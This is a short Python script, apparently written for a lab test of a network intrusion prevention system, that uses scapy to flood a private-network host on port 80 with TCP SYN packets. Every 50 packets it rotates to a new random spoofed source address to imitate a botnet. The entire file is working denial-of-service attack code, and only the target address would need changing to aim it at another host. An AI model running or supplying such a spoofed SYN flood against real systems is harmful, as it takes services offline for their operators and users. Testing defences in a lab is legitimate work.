import sys
import random
import time
import socket
from scapy.all import send, IP, TCP

TARGET_IP = "192.168.137.34" 
TARGET_PORT = 80

print(f"--- STARTING REALISTIC SPOOFED DDoS (BOTNET SIMULATION) ---")
print("Press Ctrl+C to stop...\n")

packet_count = 0
PACKETS_PER_BOT = 50 

current_fake_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
current_sport = random.randint(1024, 65535)
packets_sent_by_bot = 0

try:
    while True:
        pkt = IP(src=current_fake_ip, dst=TARGET_IP) / TCP(sport=current_sport, dport=TARGET_PORT, flags="S")
        send(pkt, verbose=False)
        
        packet_count += 1
        packets_sent_by_bot += 1
        
        if packet_count % 10 == 0:
            print(f"[*] Bot [{current_fake_ip}] sending flood... (Total: {packet_count})", end="\r")

        if packets_sent_by_bot >= PACKETS_PER_BOT:
            # Switch to a new Bot IP
            current_fake_ip = f"{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}.{random.randint(1,254)}"
            current_sport = random.randint(1024, 65535)
            packets_sent_by_bot = 0
            
            # [NEW] Check if the NIPS is actively mitigating the bots
            try:
                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                sock.settimeout(0.3)
                sock.connect((TARGET_IP, TARGET_PORT))
                sock.close()
            except:
                print(f"\n[-] BOTNET ALERT: Target {TARGET_IP} is aggressively dropping packets.")
                print("[-] The Gateway NIPS is actively mitigating the DDoS attack. Swapping bots...")
                time.sleep(0.5) # Simulates the botnet struggling to maintain connection

except KeyboardInterrupt:
    print(f"\nAttack Stopped. Total packets: {packet_count}")